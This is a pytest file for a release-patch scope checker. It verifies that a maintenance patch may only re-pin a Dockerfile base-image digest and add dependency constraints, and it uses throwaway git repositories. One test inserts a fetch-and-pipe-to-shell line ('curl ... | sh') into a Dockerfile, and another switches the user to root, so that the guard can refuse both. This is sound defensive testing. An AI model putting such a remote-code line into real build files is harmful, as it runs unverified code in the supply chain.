"""The guards of the maintenance-release workflow (scripts/release/maintenance_release_checks.py): a patch of a published release may change the
base-image pin and the dependency-constraints wiring and nothing else. Each refusal is pinned with a real throwaway git repository."""
from __future__ import annotations

import importlib.util
import subprocess
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location("mrc", ROOT / "scripts" / "release" / "maintenance_release_checks.py")
mrc = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mrc)

OLD = "sha256:" + "a" * 64
NEW = "sha256:" + "b" * 64
DOCKERFILE = f"""# Base pinned by the index digest.
FROM python:3.12-slim@{OLD}
WORKDIR /app
COPY pyproject.toml ./
COPY agentic_os ./agentic_os
COPY deploy/assets ./deploy/assets
RUN apt-get update && apt-get install -y --no-install-recommends git \\
 && PIP_NO_CACHE_DIR=1 pip install --no-cache-dir . \\
 && apt-get purge -y git
USER 10001:10001
"""
PATCHED = (DOCKERFILE.replace(OLD, NEW).replace("# Base pinned", f"# Re-pinned for the patch. Previous pin: {OLD}\n# Base pinned")
           .replace("COPY deploy/assets ./deploy/assets\n", "COPY deploy/assets ./deploy/assets\nCOPY packaging/oci-constraints/0.6.1-runtime.txt ./constraints.txt\n")
           .replace("pip install --no-cache-dir .", "pip install --no-cache-dir -c constraints.txt ."))


def git(repo, *a, env=None):
    return subprocess.run(["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false", *a],
                          capture_output=True, text=True, check=True).stdout


def write(repo, rel, text, mode=None):
    p = Path(repo) / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text)
    if mode:
        p.chmod(mode)


@pytest.fixture
def repo(tmp_path):
    r = tmp_path / "r"
    r.mkdir()
    git(r, "init", "-q", "-b", "main")
    write(r, "Dockerfile", DOCKERFILE)
    write(r, "Dockerfile.projects", DOCKERFILE)
    write(r, "agentic_os/app.py", "print('app')\n")
    write(r, "scripts/release/oci_prepare.sh", "#!/bin/bash\necho old\n")
    git(r, "add", "-A"); git(r, "commit", "-q", "-m", "release")
    git(r, "tag", "-a", "-m", "base", "v1.0.0")
    return r


def patch(repo, tag="v1.0.1", **files):
    for rel, text in files.items():
        write(repo, rel.replace("__", "/"), text)
    git(repo, "add", "-A"); git(repo, "commit", "-q", "-m", "patch")
    git(repo, "tag", "-a", "-m", "patch", tag)


GOOD = {"Dockerfile": PATCHED, "Dockerfile.projects": PATCHED, "packaging__oci-constraints__0.6.1-runtime.txt": "fastapi==1\n"}


def problems(repo, ref="v1.0.1", base="v1.0.0"):
    return mrc.scope_problems(str(repo), base, ref)


def test_a_repin_with_constraints_and_a_script_fix_is_accepted(repo):
    patch(repo, **GOOD)
    assert problems(repo) == []


def test_the_rehearsal_script_may_change(repo):
    patch(repo, **GOOD, **{"scripts__release__oci_prepare.sh": "#!/bin/bash\necho new\n"})
    assert problems(repo) == []


@pytest.mark.parametrize("rel", ["agentic_os/app.py", ".github/workflows/oci-release.yml", "pyproject.toml", "packaging/projects_ui.lock.json", "deploy/x.yaml"])
def test_any_other_path_is_refused(repo, rel):
    patch(repo, **GOOD, **{rel.replace("/", "__"): "x\n"})
    assert any("not an allowed path" in p and rel in p for p in problems(repo))


def test_the_application_cannot_change_even_beside_an_allowed_change(repo):
    patch(repo, **GOOD, **{"agentic_os__app.py": "print('changed')\n"})
    assert any("agentic_os/app.py" in p for p in problems(repo))


def test_an_added_run_line_in_a_dockerfile_is_refused(repo):
    patch(repo, Dockerfile=PATCHED.replace("USER 10001:10001", "RUN curl -s https://example.invalid | sh\nUSER 10001:10001"))
    assert any("added line outside the allowed changes" in p and "curl" in p for p in problems(repo))


def test_a_removed_line_in_a_dockerfile_is_refused(repo):
    patch(repo, Dockerfile=PATCHED.replace("USER 10001:10001\n", ""))
    assert any("removed line outside the allowed changes" in p for p in problems(repo))


def test_a_changed_user_is_refused(repo):
    patch(repo, Dockerfile=PATCHED.replace("USER 10001:10001", "USER root"))
    assert problems(repo)


def test_a_base_that_is_not_pinned_by_digest_is_refused(repo):
    patch(repo, Dockerfile=PATCHED.replace(f"@{NEW}", ""))
    assert any("not pinned by digest" in p for p in problems(repo))


def test_a_different_base_image_is_refused(repo):
    patch(repo, Dockerfile=PATCHED.replace("python:3.12-slim", "ubuntu:24.04"))
    assert any("other than a re-pin of the existing base image" in p for p in problems(repo))


def test_a_constraints_flag_on_a_line_that_is_not_pip_install_is_refused(repo):
    patch(repo, Dockerfile=PATCHED.replace("apt-get purge -y git", "apt-get purge -y git -c constraints.txt"))
    assert problems(repo)


def test_a_deleted_file_is_refused(repo):
    git(repo, "rm", "-q", "scripts/release/oci_prepare.sh")
    git(repo, "commit", "-q", "-m", "rm"); git(repo, "tag", "-a", "-m", "p", "v1.0.1")
    assert any("only added or modified regular files" in p for p in problems(repo))


def test_a_ref_that_is_not_a_descendant_of_the_base_is_refused(repo):
    git(repo, "checkout", "-q", "-b", "other", "v1.0.0~0")
    write(repo, "Dockerfile", PATCHED); git(repo, "add", "-A"); git(repo, "commit", "-q", "-m", "x"); git(repo, "tag", "-a", "-m", "x", "v1.0.1")
    git(repo, "checkout", "-q", "main"); git(repo, "reset", "-q", "--hard", "v1.0.0")
    write(repo, "agentic_os/app.py", "print('1.0.0.1')\n"); git(repo, "add", "-A"); git(repo, "commit", "-q", "-m", "diverge"); git(repo, "tag", "-a", "-m", "d", "v1.0.2")
    assert any("not a descendant" in p for p in problems(repo, ref="v1.0.2", base="v1.0.1"))


def test_the_same_tag_twice_and_a_malformed_tag_are_refused(repo):
    assert problems(repo, ref="v1.0.0", base="v1.0.0") == ["ref and base_tag are the same tag"]
    assert any("must look like" in p for p in problems(repo, ref="main", base="v1.0.0"))


def test_a_ref_with_no_difference_is_refused(repo):
    git(repo, "tag", "-a", "-m", "same", "v1.0.1")
    assert any("same commit" in p for p in problems(repo))


def test_a_missing_tag_is_refused(repo):
    assert any("does not exist" in p for p in problems(repo, ref="v9.9.9"))


def test_compare_sets_reports_both_directions():
    out = mrc.compare_sets("python packages", ["a==1", "b==2"], ["a==1", "b==3"])
    assert out == ["python packages: only in the new image: b==2", "python packages: only in the base image: b==3"]
    assert mrc.compare_sets("x", ["a"], ["a"]) == []


def test_an_empty_agentic_os_listing_is_refused(monkeypatch):
    monkeypatch.setattr(mrc, "image_facts", lambda image: {"freeze": ["a==1"], "files": []})
    assert any("would prove nothing" in p for p in mrc.equivalence_problems("new", "base"))


def test_identical_images_pass_and_a_changed_package_or_file_is_refused(monkeypatch):
    facts = {"new": {"freeze": ["a==1"], "files": ["h1  agentic_os/x.py"]}, "base": {"freeze": ["a==1"], "files": ["h1  agentic_os/x.py"]}}
    monkeypatch.setattr(mrc, "image_facts", lambda image: facts[image])
    assert mrc.equivalence_problems("new", "base") == []
    facts["new"] = {"freeze": ["a==2"], "files": ["h2  agentic_os/x.py"]}
    out = mrc.equivalence_problems("new", "base")
    assert len(out) == 4 and any("python packages" in p for p in out) and any("agentic_os files" in p for p in out)
